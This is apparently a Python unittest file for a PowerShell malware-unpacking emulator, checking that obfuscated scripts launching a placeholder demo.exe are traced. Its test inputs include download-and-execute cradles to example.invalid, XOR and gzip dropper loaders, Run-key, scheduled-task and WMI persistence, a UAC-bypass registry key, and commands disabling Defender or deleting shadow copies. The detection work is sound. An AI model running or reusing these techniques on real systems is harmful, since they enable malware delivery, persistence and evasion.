"""PowerShell analysis with inert strings, local files and virtual launches."""

import base64
import gzip
from io import BytesIO
import unittest
from zipfile import ZipFile
import zlib

import unpack_powershell
from tests.test_batch import followed, started
from tests.test_cli import pe_fixture
from unpack_script import World, command_contexts, script_contexts
from unpack_start import Start, started_as
from unpack_win32io import Win32IO

CWD = r"C:\Temp"
PATH = CWD + r"\demo.ps1"
TARGET = CWD + r"\demo.exe"
START = "Start-Process demo.exe"


class PowerShellTests(unittest.TestCase):
    def read(self, code, command="", files=()):
        disk = {name.casefold(): data for name, data in files}

        def write(path, data):
            disk[path.casefold()] = data
            return True

        def expand(text):
            return {"%sample%": "iex", "%temp%": CWD}.get(text.casefold(), text)

        world = World(expand, exists=lambda path: path.casefold() in disk,
                      directory=lambda path: path.casefold() == CWD.casefold(),
                      read=lambda path: disk.get(path.casefold()), write=write)
        steps = list(script_contexts(PATH, code.encode(), world, command, CWD))
        self.assertEqual(world.faults, [])
        return steps, world, disk

    def launches(self, steps, target=TARGET):
        return [(match[0], doubtful) for command, doubtful, cwd in steps if (match := started_as(command, target, cwd))]

    def assert_launch(self, source, tail="", doubtful=False, command=""):
        steps, _, _ = self.read(source, command)
        self.assertEqual(self.launches(steps), [(f'"{TARGET}"{tail}', doubtful)], steps)

    def test_strings_and_command_lookup(self):
        cases = (
            (r"& ('i'+'ex') ('{1} {0}' -f 'demo.exe', 'start-process')", False),
            ("$s = 'xedemo.exe'\nI\x60eX ('start-process ' + $s.Substring(2).Insert(0,'!').Remove(0,1))", False),
            ("$a='exe.omed'.ToCharArray(); [array]::Reverse($a); iex ('start-process ' + (-join $a))", False),
            ("$a = 'exe.omed'; iex ('start-process ' + (-join $a[-1..-8]))", False),
            ("$a=[char[]](105,101,120); & (-join $a) 'start-process demo.exe'", False),
            ("$a = 'Start#Process'; iex (\"$([char]83)\" + $a.Substring(1).Replace('#','-') + ' demo.exe')", False),
            ("$x = 'demo'; & ($" + "{env:sample}[0..2] -join '') \"start-process $" + "{x}.exe\"", False),
            ("$c = Get-Command Invoke-Expression; & $c ([string]::Concat('start-process ', [string]::Join('.', @('demo','exe'))))", False),
            ("$c = Get-Command '*-Expression'; & $c ([string]::Format('{0} {1}', 'start-process', 'demo.exe'))", True),
            ("sal demo Invoke-Expression; demo ((('start-process#demo.exe' -split '#') -join ' ') -replace 'DEMO','demo')", False),
            ("& ($PSHome[4]+$PSHome[30]+'x') 'start-process demo.exe'", False),
            ("$s='exe.omed ssecorp-trats'; iex (-join $s[$s.Length..0])", False),
            ("iex ('stXrt-process demo.eQe' -creplace 'X','a' -ireplace 'q','x')", False),
            ("'start-process demo.exe' | & ('ie'+'x')", False),
            ("& 'saps' demo.exe", False),
            (". ('sta'+'rt') demo.exe", False),
            ("$x='iex'; .$x 'start-process demo.exe'", False),
            ("Set-Variable -Name p -Value 'demo.exe'; start (Get-Variable p -ValueOnly)", False),
            ("nv p 'demo.exe'; start (gv p).Value", False),
            ("iex ('start-process ' +\n 'demo.exe')", False),
            ("Microsoft.PowerShell.Management\\Start-Process demo.exe", False),
            ("$e=New-Object System.Text.UTF8Encoding; iex $e.GetString([Convert]::FromBase64String('" +
             base64.b64encode(START.encode()).decode() + "'))", False),
        )
        for source, doubtful in cases:
            with self.subTest(source=source):
                self.assert_launch(source, doubtful=doubtful)

    def test_encoded_command_prefixes(self):
        encoded = base64.b64encode(START.encode("utf-16le")).decode()
        flags = ("ec", *("encodedcommand"[:size] for size in range(1, len("encodedcommand") + 1)))
        for flag in flags:
            with self.subTest(flag=flag):
                steps = command_contexts(f"powershell -NoP -{flag.upper()} {encoded}", World(), CWD)
                self.assertEqual(self.launches(steps), [(f'"{TARGET}"', False)])

    def test_encodings_and_embedded_source(self):
        plain = START.encode()
        for encoding, text in (("UTF8", plain), ("Unicode", START.encode("utf-16le")), ("ASCII", plain), ("Default", plain),
                               ("GetEncoding(1252)", plain)):
            with self.subTest(encoding=encoding):
                self.assert_launch("$s = [Text.Encoding]::" + encoding +
                                   f".GetString([Convert]::FromHexString('{text.hex()}')); $s | iex")
        self.assert_launch("$x = [Convert]::ToByte('64',16); $y = [Convert]::ToInt32('65',16); "
                           "iex ('start-process ' + (-join [char[]]($x,$y,109,111,46,101,120,101)))")
        self.assert_launch("iex @'\nstart-process demo.exe\n'@")
        for name in ("$PSCommandPath", "$MyInvocation.MyCommand.Path"):
            self.assert_launch(f"$code = ((Get-Content {name} -Raw -Encoding UTF8) -split '# marker')[2]\n"
                               "iex $code\nexit\n# marker\nstart-process demo.exe")

    def test_byte_loops_decode_text(self):
        raw = START.encode()
        for loop, encoded in (
            ("for ($i=0; $i -lt $b.Length; $i++) { $b[$i] = $b[$i] -bxor $k[$i % $k.Count] }",
             bytes(value ^ (3, 7)[i % 2] for i, value in enumerate(raw))),
            ("$o=@(); foreach ($x in $b) { $o += $x - 2 }; $b=$o", bytes(value + 2 for value in raw)),
            ("$b = $b | % { $_ + 2 }", bytes(value - 2 for value in raw)),
            ("$i=0; while ($i -lt $b.Length) { $b[$i] -= 1; $i++ }", bytes(value + 1 for value in raw)),
            ("$i=0; do { $b[$i] -= 1; $i++ } while ($i -lt $b.Length)", bytes(value + 1 for value in raw)),
        ):
            with self.subTest(loop=loop):
                self.assert_launch(f"$k=3,7; $b=[Convert]::FromHexString('{encoded.hex()}'); {loop}; "
                                   "iex ([Text.Encoding]::UTF8.GetString($b))")

    def test_stream_read_and_copy(self):
        plain = START.encode()
        for kind, compressed in (("GZipStream", gzip.compress(plain)), ("DeflateStream", zlib.compress(plain)[2:-4])):
            prefix = (f"$b=[Convert]::FromBase64String('{base64.b64encode(compressed).decode()}'); "
                      "$ms=New-Object IO.MemoryStream(,$b); "
                      f"$zip=[IO.Compression.{kind}]::new($ms,[IO.Compression.CompressionMode]::Decompress); ")
            with self.subTest(kind=kind):
                self.assert_launch(prefix + "$r=[IO.StreamReader]::new($zip); iex ($r.ReadToEnd())")
                self.assert_launch(f"iex (New-Object IO.StreamReader(New-Object IO.Compression.{kind}([IO.MemoryStream]"
                                   f"[Convert]::FromBase64String('{base64.b64encode(compressed).decode()}'),"
                                   "[IO.Compression.CompressionMode]::Decompress))).ReadToEnd()")
                self.assert_launch(prefix + "$o=[IO.MemoryStream]::new(); $zip.CopyTo($o); "
                                   "iex ([Text.Encoding]::UTF8.GetString($o.ToArray()))")

    def test_known_keys(self):
        # AES-CBC published test vector, whose block decrypts to the bytes below.
        key = "2b7e151628aed2a6abf7158809cf4f3c"
        iv = "000102030405060708090a0b0c0d0e0f"
        encrypted = "7649abac8119b246cee98e9b12e9197d"
        secure = ("76492d1116743f0423413b16050a5345MgB8AGEAbwBlAG8AYgBEAG0AbABzADQANwBpAG0AcABZAHUASgBLAEwARgBMAGcAPQA9AHwA"
                  "NgA4ADAAYwA2ADEANgAwAGQANAAwAGUANwBmAGUAOQAyADAAMAAyADkAZgA4ADcAOQA4ADYAZQBmADcAYgAzAA==")
        text = ("$a=[Security.Cryptography.Aes]::Create(); "
                f"$a.Key=[Convert]::FromHexString('{key}'); $a.IV=[Convert]::FromHexString('{iv}'); "
                f"$data=[Convert]::FromHexString('{encrypted}'); "
                "$a.Padding=[Security.Cryptography.PaddingMode]::None; "
                "[IO.File]::WriteAllBytes('block.dat',$a.CreateDecryptor().TransformFinalBlock($data,0,$data.Length)); "
                f"$s=ConvertTo-SecureString '{secure}' -Key ([byte[]](1..16)); "
                "$c=[PSCredential]::new('analyst',$s); "
                "[IO.File]::WriteAllText('text.dat',$c.GetNetworkCredential().Password)")
        _, _, disk = self.read(text)
        self.assertEqual(disk[CWD.casefold() + r"\block.dat"], bytes.fromhex("6bc1bee22e409f96e93d7e117393172a"))
        self.assertEqual(disk[CWD.casefold() + r"\text.dat"], b"fixture")

    def test_tripledes_known_key(self):
        if unpack_powershell._ps_des_api() is None:
            self.skipTest("TripleDES needs libcrypto EVP")
        text = ("$cipher=[Security.Cryptography.TripleDES]::Create(); "
                "$key=[Convert]::FromHexString('0123456789ABCDEFFEDCBA987654321089ABCDEF01234567'); "
                "$iv=[Convert]::FromHexString('1234567890ABCDEF'); "
                "$data=[Convert]::FromHexString('72EB29537C506D9E'); "
                "[IO.File]::WriteAllBytes('text.dat',$cipher.CreateDecryptor($key,$iv).TransformFinalBlock($data,0,$data.Length))")
        _, _, disk = self.read(text)
        self.assertEqual(disk[CWD.casefold() + r"\text.dat"], b"fixture")

    def test_functions_conditions_and_invocations(self):
        self.assert_launch("param([string]$Name = ('demo' + '.exe'))\n"
                           "function Get-Name([string]$n = $Name) { return $n }\n"
                           "$n = Get-Name\n"
                           "if (($n -eq 'demo.exe')) { switch (2) { 1 { start bad.exe } 2 { start $n; break } } } "
                           "else { start bad.exe }")
        self.assert_launch("param([string]$Name='bad.exe')\nstart $Name", command=f'"{PATH}" -Name demo.exe')
        self.assert_launch("try { throw 'test'; start bad.exe } catch { $p='demo.exe' } finally { start $p }")
        for source in (
            "[ScriptBlock]::Create('start-process demo.exe').Invoke()",
            "$s = [ScriptBlock]::Create('start-process demo.exe'); Invoke-Command -ScriptBlock $s",
            "[ScriptBlock]::Create('param($p); start $p').Invoke('demo.exe')",
            "$s = { param($p); start $p }; Invoke-Command -ScriptBlock $s -ArgumentList 'demo.exe'",
            "$s = { start-process demo.exe }; & $s",
            "Invoke-Command { start-process demo.exe }",
            "Invoke-Command { param($p); start $p } -ArgumentList 'demo.exe'",
            "$ExecutionContext.InvokeCommand.InvokeScript('start-process demo.exe')",
            "$w = .('new-object') -ComObject WScript.Shell; $w.Run('demo.exe')",
            "$w = [wmiClass]'Win32_Process'; $w.Create('demo.exe')",
            "$a = @{ FilePath='demo.exe'; ArgumentList='/q' }; Start-Process @a",
            "function Go { [CmdletBinding()] param([Parameter(Mandatory=$true)][string]$p, [switch]$h, $q='demo.exe') "
            "if ($p -eq 'x') { start $q } }; Go -h -p x",
            "$c = [ordered]@{ p='demo.exe' }; start $c.p",
            "$c = [pscustomobject]@{ p='demo.exe' }; start $c.p",
            "Invoke-Command -ScriptBlock { param($p) start $p } -ArgumentList 'demo.exe'",
            "Start-Job -ScriptBlock { param($p) start $p } -ArgumentList 'demo.exe'",
            "icm ([scriptblock]::Create('start-process demo.exe'))",
            "$d = Split-Path -Parent $PSCommandPath; start \"$d\\demo.exe\"",
        ):
            with self.subTest(source=source):
                self.assert_launch(source, " /q" if "@a" in source else "")

    def test_files_downloads_and_unknown_starts(self):
        text = ("Set-Content -Path demo.exe -Value ([byte[]](65,66)) -Encoding Byte; "
                "Add-Content demo.exe ([byte[]](67,68)) -Encoding Byte; "
                "Copy-Item demo.exe other.exe; "
                "iwr 'https://example.invalid/demo' -OutFile demo.exe; "
                "& $unknown; start other.exe")
        steps, world, disk = self.read(text)
        self.assertEqual(disk[TARGET.casefold()], b"ABCD")
        self.assertEqual(disk[(CWD + r"\other.exe").casefold()], b"ABCD")
        self.assertIsNone(world.state(TARGET))
        self.assertEqual(world.observations, [("download-url", "https://example.invalid/demo", False)])
        self.assertEqual([doubtful for command, doubtful, _ in steps if command.startswith("$")], [True])
        self.assertEqual(self.launches(steps, CWD + r"\other.exe"), [(f'"{CWD}\\other.exe"', False)])
        for request in (
            "Start-BitsTransfer -Source 'https://example.invalid/demo' -Destination demo.exe",
            "$w=New-Object Net.WebClient; $w.DownloadFile('https://example.invalid/demo','demo.exe')",
        ):
            with self.subTest(request=request):
                _, world, _ = self.read(request)
                self.assertIsNone(world.state(TARGET))
                self.assertEqual(world.observations, [("download-url", "https://example.invalid/demo", False)])

    def test_requests_inside_expressions(self):
        url = "https://example.invalid/a"
        for source in (
            f"iex (New-Object Net.WebClient).DownloadString('{url}')",
            f"$c=New-Object Net.WebClient; iex $c.DownloadString('{url}')",
            f"iex (iwr {url} -UseBasicParsing).Content",
            f"iex (irm '{url}')",
            f"$w=New-Object Net.WebClient; $w.DownloadFileAsync([uri]'{url}', 'a.exe')",
            f"$x=New-Object -ComObject MSXML2.XMLHTTP; $x.open('GET','{url}',$false)",
            f"$r=[Net.WebRequest]::Create('{url}')",
            f"$b=$h.GetByteArrayAsync('{url}').Result",
            f"wget {url} -OutFile a.exe",
            f"curl {url} | iex",
        ):
            with self.subTest(source=source):
                _, world, _ = self.read(source)
                self.assertIn(("download-url", url, False), world.observations)
        _, world, _ = self.read(f"curl -o a.exe {url}; Write-Host '(irm {url}/b)'")
        self.assertNotIn(("download-url", url + "/b", False), world.observations)
        self.assertIn("windows-tool", [kind for kind, _, _ in world.observations])
        _, world, _ = self.read("Set-WmiInstance -Class CommandLineEventConsumer -Arguments @{Name='x'}")
        self.assertEqual([kind for kind, _, _ in world.observations], ["windows-tool"])

    def test_start_redirects_and_scope(self):
        steps, world, _ = self.read("Start-Process demo.exe -NoNewWindow -Wait -RSO log.txt -RSE error.txt")
        self.assertEqual(self.launches(steps), [(f'"{TARGET}"', False)])
        self.assertIsNone(world.state(CWD + r"\log.txt"))
        self.assertIsNone(world.state(CWD + r"\error.txt"))
        self.assert_launch("$p='bad.exe'; function Set-Target { $script:p='demo.exe' }; Set-Target; start $p")
        self.assert_launch("$p='demo.exe'; Start-Job { start $using:p }")

    def test_readonly_attributes_preserve_existing_bytes(self):
        path = CWD + r"\test.dat"
        for protect, release in (
            ("attrib +r test.dat", "attrib -r test.dat"),
            ("[IO.File]::SetAttributes('test.dat',[IO.FileAttributes]::ReadOnly)",
             "[IO.File]::SetAttributes('test.dat',[IO.FileAttributes]::Normal)"),
        ):
            with self.subTest(protect=protect):
                blocked = protect + "; [IO.File]::WriteAllText('test.dat','changed')"
                _, _, disk = self.read(blocked, files=[(path, b"original")])
                self.assertEqual(disk[path.casefold()], b"original")
                _, _, disk = self.read(blocked + "; " + release + "; [IO.File]::WriteAllText('test.dat','changed')",
                                       files=[(path, b"original")])
                self.assertEqual(disk[path.casefold()], b"changed")

    def test_archive_and_fileless_observations(self):
        archive = BytesIO()
        with ZipFile(archive, "w") as handle:
            handle.writestr("dir/marker.txt", "fixture")
        zip_path = CWD + r"\fixture.zip"
        text = ("Expand-Archive fixture.zip out; "
                "$a=[Reflection.Assembly]::Load([byte[]](1,2,3)); $a.EntryPoint.Invoke($null,$null); "
                "Add-Type -TypeDefinition 'public class Fixture {}'")
        steps, world, disk = self.read(text, files=[(zip_path, archive.getvalue())])
        self.assertEqual(disk[CWD.casefold() + r"\out\dir\marker.txt"], b"fixture")
        self.assertEqual(world.observations, [("assembly-bytes", b"\1\2\3", False),
                                              ("add-type-source", "public class Fixture {}", False)])
        self.assertTrue(any(doubtful and command.startswith("$") for command, doubtful, _ in steps))

    def test_what_changes_windows_is_noted(self):
        lines = ("Stop-Service WinDefend -Force", "Set-MpPreference -DisableRealtimeMonitoring $true", "sc.exe stop WinDefend",
                 "Remove-Item HKLM:\\Software\\X -Recurse", "Remove-ItemProperty -Path HKCU:\\Software\\X -Name y", "kill -Name a",
                 "[Microsoft.Win32.Registry]::SetValue('HKEY_CURRENT_USER\\a','b','c')", "Clear-EventLog -LogName System",
                 "vssadmin.exe delete shadows /all")
        for line in lines:
            with self.subTest(line=line):
                _, world, _ = self.read(line)
                self.assertEqual(world.observations, [("windows-tool", line, False)])
        _, world, _ = self.read("if ($unknown) { Stop-Process -Name a }")
        self.assertEqual(world.observations, [("windows-tool", "Stop-Process -Name a", True)])
        for line in ("Get-Service WinDefend", "Remove-Item C:\\Work\\x.txt", "Get-ItemProperty HKLM:\\Software\\X", "sc x.txt y",
                     "Start-Process demo.exe", "'Stop-Service a'"):
            with self.subTest(line=line):
                self.assertEqual(self.read(line)[1].observations, [])

    def test_one_bad_operation_preserves_the_rest(self):
        text = ("$x = 'a'.Substring(-1); iex $x; "
                "$buffer = [byte[]]::new(999999999); "
                "if ($unknown) { iwr 'https://example.invalid/possible' -OutFile one.dat }; "
                "start demo.exe")
        steps, world, _ = self.read(text)
        self.assertEqual(self.launches(steps), [(f'"{TARGET}"', False)])
        self.assertTrue(world.cut)
        self.assertEqual(world.observations, [("download-url", "https://example.invalid/possible", True)])


class FollowedPowerShellTests(unittest.TestCase):
    def test_common_dropper_scripts(self):
        program = bytes(pe_fixture())
        text = base64.b64encode(program).decode()
        big = program * 4  # More bytes than a loop is followed for.
        coded = base64.b64encode(bytes(value ^ 65 for value in big)).decode()
        read = f"$d=[Convert]::FromBase64String('{coded}')\n"
        write = "\n[IO.File]::WriteAllBytes('C:\\Work\\w.exe',[byte[]]$d); saps C:\\Work\\w.exe"
        own = started(r'"C:\Work\w.exe"')
        startup = r"$s=[Environment]::GetFolderPath('Startup')" + "\n"
        cases = (
            (read + "for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i] -bxor 65}" + write, own, big),
            (read + "$d=$d | % { $_ -bxor 0x41 }" + write, own, big),
            (read + "foreach($i in 0..($d.Length-1)){$d[$i]=$d[$i] -bxor 65}" + write, own, big),
            (read + "0..($d.Length-1) | % { $d[$_] = $d[$_] -bxor 65 }" + write, own, big),
            (f"function D($h){{ $r=New-Object byte[] ($h.Length/2); for($i=0;$i -lt $h.Length;$i+=2){{ "
             f"$r[$i/2]=[Convert]::ToByte($h.Substring($i,2),16) }}; return $r }}\n"
             f"Set-Content C:\\Work\\w.exe -Value (D '{program.hex()}') -Encoding Byte; & C:\\Work\\w.exe", own, program),
            ("$t=Get-Content -Raw $PSCommandPath\n$b=$t.Substring($t.LastIndexOf('#::')+3).Trim()\n"
             "[IO.File]::WriteAllBytes('C:\\Work\\w.exe',[Convert]::FromBase64String($b)); & C:\\Work\\w.exe\n#::" + text,
             own, program),
            ("(" + "'" + "~".join(str(ord(c)) for c in "saps C:\\Work\\a.exe z") + "' -split '~' | % {[char][int]$_}) -join '' | IEX",
             started(r'"C:\Work\a.exe" z'), None),
            (startup + "$l=(New-Object -ComObject WScript.Shell).CreateShortcut($s+'\\u.lnk')\n"
             "$l.TargetPath='C:\\Work\\a.exe'\n$l.Arguments='-x'\n$l.Save()", {("scheduled", r'"C:\Work\a.exe" -x', False)}, None),
            ('Set-Content "$([Environment]::GetFolderPath(\'Startup\'))\\u.bat" "C:\\Work\\a.exe b"',
             {("scheduled", r'"C:\Work\a.exe" b', False)}, None),
        )
        scheduled = {("scheduled", r'"C:\Work\a.exe" z', False)}
        cases += (
            (r"$a=New-ScheduledTaskAction 'C:\Work\a.exe' z; Register-ScheduledTask Up -Action $a", scheduled, None),
            (r"$a=@(New-ScheduledTaskAction -Execute C:\Work\a.exe -Argument z); Register-ScheduledTask Up -Action $a",
             scheduled, None),
            (r"$p=@{TaskName='Up'; Action=(New-ScheduledTaskAction -Execute C:\Work\a.exe -Argument z)}; "
             "Register-ScheduledTask @p", scheduled, None),
            (r"[Microsoft.Win32.Registry]::SetValue('HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run',"
             r"'Up','C:\Work\a.exe z')", scheduled, None),
            (r"foreach($f in Get-ChildItem C:\Work -Filter a*.exe){ & $f.FullName z }", started(r'"C:\Work\a.exe" z'), None),
            (r"if (Test-Path -Path C:\Work\a.exe -PathType Leaf) { saps C:\Work\a.exe z }", started(r'"C:\Work\a.exe" z'), None),
        )
        cases += (((read + "for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i] -bxor 65}\n"
                    "Set-Content C:\\Work\\w.exe -Value $d -Encoding Byte; saps C:\\Work\\w.exe").replace(
                        coded, base64.b64encode(bytes(value ^ 65 for value in program * 64)).decode()), own, program * 64),)
        for code, expected, written in cases:
            with self.subTest(code=code[-80:]):
                launches, _, disk = followed(r"powershell -File C:\Work\go.ps1", {"go.ps1": code, "a.exe": program})
                self.assertLessEqual(expected, launches)
                if written is not None:
                    self.assertEqual(disk[r"c:\work\w.exe"], written)

    def test_the_default_value_of_a_registry_key_is_recorded(self):
        key = r"HKCU:\Software\Classes\ms-settings\Shell\Open\command"
        for command in (f"New-Item -Path {key} -Value a.exe -Force", f"Set-Item {key} a.exe"):
            with self.subTest(command=command):
                io = Win32IO(None, 8, Start.first(b"parent", "parent.exe"), 0x140000000, {})
                io.note_started(f'powershell -c "{command}"')
                self.assertEqual(list(io.potential_starts),
                                 [(r"hkcu\software\classes\ms-settings\shell\open\command", "")])

    def test_what_cannot_be_told_is_not_written_as_text(self):
        _, _, disk = followed(r"powershell -File C:\Work\go.ps1", {"go.ps1": "sc C:\\Work\\w.txt $t.Substring($t.Length)"})
        self.assertNotIn(b"unknown", disk.get(r"c:\work\w.txt", b""))

    def test_random_names_streams_subscriptions_and_registry_objects(self):
        program = bytes(pe_fixture())
        read = f"$d=[Convert]::FromBase64String('{base64.b64encode(program).decode()}')\n"
        write = "\n[IO.File]::WriteAllBytes($p,$d); saps $p"
        temp = r"$env:TEMP + '\' + "
        for name in ("$p=Join-Path $env:TEMP ([guid]::NewGuid().ToString('N') + '.exe')",
                     f"$p={temp}(New-Guid).Guid + '.exe'", f"$p={temp}$(Get-Random -Maximum 9999).ToString() + '.exe'",
                     f"$p={temp}(-join (65..90 | Get-Random -Count 8 | % {{[char]$_}})) + '.exe'",
                     f"$p={temp}[IO.Path]::GetRandomFileName() -replace '\\..*$'",
                     f"$p={temp}(-join (1..4 | % {{ '{{0:x2}}' -f (Get-Random -Max 256) }})) + '.exe'",
                     "$p=[IO.Path]::GetTempFileName() + '.exe'", "$p=(New-TemporaryFile).FullName"):
            with self.subTest(name=name):
                launches, _, disk = followed(r"powershell -File C:\Work\go.ps1", {"go.ps1": read + name + write})
                (run, command, doubtful), = launches
                self.assertEqual((run, doubtful), ("started", False))
                self.assertEqual(disk[command.split('"')[1].casefold()], program)
        for code in ("$f=[IO.File]::Create($p); $f.Write($d,0,$d.Length); $f.Close()",
                     "$f=New-Object IO.FileStream $p,'Create'; $f.Write($d,0,$d.Length)",
                     "$f=[IO.File]::Open($p,[IO.FileMode]::Create); $m=New-Object IO.MemoryStream(,$d); $m.CopyTo($f)"):
            with self.subTest(code=code):
                _, _, disk = followed(r"powershell -File C:\Work\go.ps1",
                                      {"go.ps1": read + "$p='C:\\Work\\w.exe'\n" + code})
                self.assertEqual(disk[r"c:\work\w.exe"], program)
        run = r"HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
        scheduled, ran = {("scheduled", r'"C:\Work\a.exe" z', False)}, started(r'"C:\Work\a.exe" z')
        for code, expected in (
                ("$w=[IO.File]::CreateText('C:\\Work\\x.bat'); $w.WriteLine('a.exe z'); $w.Close(); & C:\\Work\\x.bat", ran),
                ("$w=New-Object IO.StreamWriter('C:\\Work\\x.bat'); $w.Write('a.exe z'); $w.Dispose(); & C:\\Work\\x.bat", ran),
                ("Set-WmiInstance -Namespace root\\subscription -Class CommandLineEventConsumer "
                 "-Arguments @{Name='U';CommandLineTemplate='C:\\Work\\a.exe z'}", scheduled),
                ("$a=@{Name='U';ScriptingEngine='VBScript';ScriptText='CreateObject(\"WScript.Shell\").Run \"C:\\Work\\a.exe z\"'}\n"
                 "New-CimInstance -Namespace root/subscription -ClassName ActiveScriptEventConsumer -Property $a", scheduled),
                (f"cd {run}; Set-ItemProperty . U 'C:\\Work\\a.exe z'", scheduled),
                (f"Push-Location {run}; New-ItemProperty -Path . -Name U -Value 'C:\\Work\\a.exe z'; Pop-Location", scheduled),
                (f"(Get-Item '{run}').SetValue('U','C:\\Work\\a.exe z')", scheduled),
                ("[Microsoft.Win32.Registry]::CurrentUser.OpenSubKey('Software\\Microsoft\\Windows\\CurrentVersion\\Run', $true)"
                 ".SetValue('U','C:\\Work\\a.exe z')", scheduled),
                ("Start-Process \u2013FilePath \u201cC:\\Work\\a.exe\u201d \u2013ArgumentList \u2018z\u2019", ran),
                ("switch -Wildcard ('win10-x64') { '*x64' { saps C:\\Work\\a.exe z } '*x86' { saps C:\\Work\\b.exe } }", ran),
                ("switch -Regex ('10.0') { '^10\\.' { saps C:\\Work\\a.exe z } default { saps C:\\Work\\b.exe } }", ran),
                ("if ((Get-Random -Maximum 2) -eq 0) { saps C:\\Work\\a.exe z }", {(None, r'"C:\Work\a.exe" z', True)})):
            with self.subTest(code=code[:80]):
                launches, _, _ = followed(r"powershell -File C:\Work\go.ps1", {"go.ps1": code, "a.exe": program})
                self.assertLessEqual(expected, launches)
                self.assertNotIn(r'"C:\Work\b.exe"', {command for _, command, _ in launches})
        steps = PowerShellTests.read(self, "$s=(New-Object Net.WebClient).OpenRead('http://x.invalid/s')")[1].observations
        self.assertIn(("download-url", "http://x.invalid/s", False), steps)

    def test_what_loaders_put_together(self):
        program = bytes(pe_fixture())
        coded = base64.b64encode(program).decode()
        run = r"HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
        ran = started(r'"C:\Work\a.exe" z')
        doubted = {(None, r'"C:\Work\a.exe" z', True)}
        scheduled = {("scheduled", r'"C:\Work\a.exe" z', False)}
        for code, expected in (
                (f"if ($x.Ok()) {{ $k='{run}'; $d='C:\\Work'; Set-ItemProperty -Path $k -Name U -Value \"$d\\a.exe z\" }}", doubted),
                ("$s='saps C:\\Work\\a.exe z'; $e=[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($s)); "
                 "powershell -enc $e", ran),
                ("$l=@(); $l+='@echo off'; $l+='C:\\Work\\a.exe z'; $l | Out-File C:\\Work\\x.bat -Encoding ascii; "
                 "& C:\\Work\\x.bat", ran),
                ("$ok=$false; $i=0; if (-not $ok -and ($i -lt 3 -or $x)) { saps C:\\Work\\a.exe z }", ran),
                (f"$ws=New-Object -ComObject WScript.Shell; $ws.RegWrite('HKCU\\{run[6:]}\\U', 'C:\\Work\\a.exe z')", scheduled),
                ("$c=@{Dir='C:\\Work'}; saps (Join-Path $c.Dir a.exe) z", ran)):
            with self.subTest(code=code[:80]):
                launches, _, _ = followed(r"powershell -File C:\Work\go.ps1", {"go.ps1": code, "a.exe": program})
                self.assertLessEqual(expected, launches)
        code = (f"$d=[Convert]::FromBase64String('{base64.b64encode(gzip.compress(program)).decode()}')\n"
                "$m=New-Object IO.MemoryStream; $m.Write($d,0,$d.Length); [void]$m.Seek(0,0)\n"
                "$z=New-Object IO.Compression.GZipStream($m,[IO.Compression.CompressionMode]::Decompress)\n"
                "$o=New-Object IO.MemoryStream; $z.CopyTo($o); [IO.File]::WriteAllBytes('C:\\Work\\w.exe',$o.ToArray())")
        _, _, disk = followed(r"powershell -File C:\Work\go.ps1", {"go.ps1": code})
        self.assertEqual(disk[r"c:\work\w.exe"], program)


if __name__ == "__main__":
    unittest.main()
